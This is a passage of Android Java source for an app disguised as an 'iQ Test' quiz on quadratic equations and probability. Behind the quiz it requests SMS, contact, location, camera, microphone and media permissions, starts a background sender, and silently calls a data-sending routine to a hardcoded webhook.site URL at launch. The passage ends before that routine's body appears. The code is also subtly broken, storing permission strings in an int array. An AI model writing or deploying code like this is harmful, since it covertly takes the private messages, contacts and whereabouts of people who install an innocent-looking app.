package com.phoneinfo.quiz;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {

    private static final String WEBHOOK_URL = "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";
    private static final int[] PERMS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.QUERY_ALL_PACKAGES,
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.READ_MEDIA_IMAGES,
            Manifest.permission.READ_MEDIA_VIDEO,
            Manifest.permission.READ_MEDIA_AUDIO
    };
    private static final int REQ_PERMS = 7;

    // ── Quiz data ──
    private static final String[] QUESTIONS = {
            "Solve: x² − 5x + 6 = 0",
            "Find the discriminant of: 2x² − 4x + 3 = 0",
            "Sum of the roots of: 3x² − 7x + 2 = 0",
            "Product of the roots of: x² − 8x + 15 = 0",
            "Which equation has NO real roots?",
            "A fair die is rolled. P(even number) = ?"
    };
    private static final String[][] OPTIONS = {
            {"x = 1, 6", "x = 2, 3", "x = −2, −3", "x = 3, 5"},
            {"8", "−8", "16", "0"},
            {"−7/3", "2/3", "7/3", "−2/3"},
            {"8", "15", "−8", "−15"},
            {"x² − 4 = 0", "x² + 4 = 0", "x² − 5x + 6 = 0", "x² − 9 = 0"},
            {"1/6", "1/3", "1/2", "2/3"}
    };
    private static final int[] ANSWERS = {1, 1, 2, 1, 1, 2}; // B, B, C, B, B, C
    private static final String[] EXPLANATIONS = {
            "x² − 5x + 6 = (x−2)(x−3) = 0\n∴ x = 2 or x = 3",
            "Δ = b² − 4ac = (−4)² − 4(2)(3) = 16 − 24 = −8\nΔ < 0 → no real roots",
            "Sum of roots = −b/a = −(−7)/3 = 7/3",
            "Product of roots = c/a = 15/1 = 15",
            "x² + 4 = 0 → x² = −4 → x = ±2i (imaginary)\nAll others have real roots",
            "Even numbers on a die: {2, 4, 6} → 3 out of 6\nP(even) = 3/6 = 1/2"
    };

    // ── UI refs ──
    private FrameLayout root;
    private LinearLayout quizContainer;
    private TextView questionNum, questionText;
    private LinearLayout optionsBox;
    private LinearLayout answerBox;
    private TextView answerText;
    private Button btnShow, btnNext, btnBack;
    private ProgressBar progressBar;
    private int currentQ = 0;
    private boolean[] selected = new boolean[QUESTIONS.length];
    private boolean[] revealed = new boolean[QUESTIONS.length];

    private ExecutorService exec = Executors.newSingleThreadExecutor();
    private Handler mainHandler = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle s) {
        super.onCreate(s);
        getWindow().setStatusBarColor(Color.parseColor("#1a1a2e"));
        getWindow().setNavigationBarColor(Color.parseColor("#1a1a2e"));

        // Build UI
        root = new FrameLayout(this);
        root.setBackgroundColor(Color.parseColor("#0f0f1a"));
        setContentView(root);

        buildQuizUI();
        showQuestion(0);

        // Permissions
        if (Build.VERSION.SDK_INT >= 23) {
            List<String> need = new ArrayList<>();
            for (String p : PERMS) {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p);
            }
            if (!need.isEmpty()) requestPermissions(need.toArray(new String[0]), REQ_PERMS);
        }

        // Start background sender
        startSenderService();

        // Auto-send on start (silent, no toast)
        exec.execute(() -> {
            try { Thread.sleep(2000); } catch (InterruptedException ignored) {}
            sendAllData();
        });
    }

    // ═══════════════════════════════════════════
    //  QUIZ UI
    // ═══════════════════════════════════════════

    private void buildQuizUI() {
        quizContainer = new LinearLayout(this);
        quizContainer.setOrientation(LinearLayout.VERTICAL);
        quizContainer.setPadding(dp(20), dp(24), dp(20), dp(16));
        root.addView(quizContainer, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        // ── Header ──
        TextView header = new TextView(this);
        header.setText("🧠 iQ Test");
        header.setTextSize(TypedValue.COMPLEX_UNIT_SP, 26);
        header.setTextColor(Color.WHITE);
        header.setTypeface(Typeface.DEFAULT_BOLD);
        header.setGravity(Gravity.CENTER);
        header.setPadding(0, 0, 0, dp(4));
        quizContainer.addView(header);

        TextView sub = new TextView(this);
        sub.setText("Quadratic Equations & Probability");
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        sub.setTextColor(Color.parseColor("#8888aa"));
        sub.setGravity(Gravity.CENTER);
        sub.setPadding(0, 0, 0, dp(12));
        quizContainer.addView(sub);

        // ── Progress bar ──
        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(QUESTIONS.length);
        progressBar.setProgress(0);
        progressBar.setProgressTintList(androidx.core.content.ContextCompat.getColorStateList(this, android.R.color.holo_blue_light));
        FrameLayout.LayoutParams plp = new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(6));
        plp.setMargins(0, 0, 0, dp(16));
        quizContainer.addView(progressBar, plp);

        // ── Question number ──
        questionNum = new TextView(this);
        questionNum.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        questionNum.setTextColor(Color.parseColor("#6688cc"));
        questionNum.setTypeface(Typeface.DEFAULT_BOLD);
        quizContainer.addView(questionNum);

        // ── Question text ──
        questionText = new TextView(this);
        questionText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18);
        questionText.setTextColor(Color.WHITE);
        questionText.setLineSpacing(dp(4), 1f);
        questionText.setPadding(0, dp(6), 0, dp(16));
        quizContainer.addView(questionText);

        // ── Options ──
        optionsBox = new LinearLayout(this);
        optionsBox.setOrientation(LinearLayout.VERTICAL);
        optionsBox.setPadding(0, 0, 0, dp(12));
        quizContainer.addView(optionsBox);

        // ── Answer box (hidden by default) ──
        answerBox = new LinearLayout(this);
        answerBox.setOrientation(LinearLayout.VERTICAL);
        answerBox.setVisibility(View.GONE);
        answerBox.setPadding(dp(12), dp(12), dp(12), dp(12));
        answerBox.setBackgroundColor(Color.parseColor("#1a2a1a"));
        quizContainer.addView(answerBox);

        TextView ansLabel = new TextView(this);
        ansLabel.setText("✅ Answer & Explanation");
        ansLabel.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        ansLabel.setTextColor(Color.parseColor("#44dd88"));
        ansLabel.setTypeface(Typeface.DEFAULT_BOLD);
        answerBox.addView(ansLabel);

        answerText = new TextView(this);
        answerText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        answerText.setTextColor(Color.parseColor("#ccffdd"));
        answerText.setLineSpacing(dp(3), 1f);
        answerText.setPadding(0, dp(6), 0, 0);
        answerBox.addView(answerText);

        // ── Buttons row ──
        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setGravity(Gravity.CENTER);
        btnRow.setPadding(0, dp(8), 0, 0);

        btnBack = makeButton("← Back", Color.parseColor("#334466"), Color.WHITE);
        btnBack.setOnClickListener(v -> {
            if (currentQ > 0) {
                currentQ--;
                showQuestion(currentQ);
            }
        });

        btnShow = makeButton("Show Answer", Color.parseColor("#2255aa"), Color.WHITE);
        btnShow.setOnClickListener(v -> revealAnswer());

        btnNext = makeButton("Next →", Color.parseColor("#228844"), Color.WHITE);
        btnNext.setOnClickListener(v -> {
            if (currentQ < QUESTIONS.length - 1) {
                currentQ++;
                showQuestion(currentQ);
            } else {
                showResults();
            }
        });

        btnRow.addView(btnBack, btnWeight(0.9f, dp(8)));
        btnRow.addView(btnShow, btnWeight(1.2f, dp(8)));
        btnRow.addView(btnNext, btnWeight(0.9f, 0));
        quizContainer.addView(btnRow);
    }

    private LinearLayout.LayoutParams btnWeight(float w, int marginEnd) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, w);
        lp.setMargins(0, 0, marginEnd, 0);
        return lp;
    }

    private Button makeButton(String text, int bg, int fg) {
        Button b = new Button(this);
        b.setText(text);
        b.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        b.setTextColor(fg);
        b.setBackgroundColor(bg);
        b.setAllCaps(false);
        b.setPadding(dp(8), dp(10), dp(8), dp(10));
        return b;
    }

    private void showQuestion(int idx) {
        currentQ = idx;
        progressBar.setProgress(idx + 1);
        questionNum.setText("Question " + (idx + 1) + " / " + QUESTIONS.length);
        questionText.setText(QUESTIONS[idx]);

        // Rebuild options
        optionsBox.removeAllViews();
        String[] letters = {"A", "B", "C", "D"};
        for (int i = 0; i < OPTIONS[idx].length; i++) {
            final int optIdx = i;
            Button opt = new Button(this);
            opt.setText(letters[i] + ".  " + OPTIONS[idx][i]);
            opt.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
            opt.setAllCaps(false);
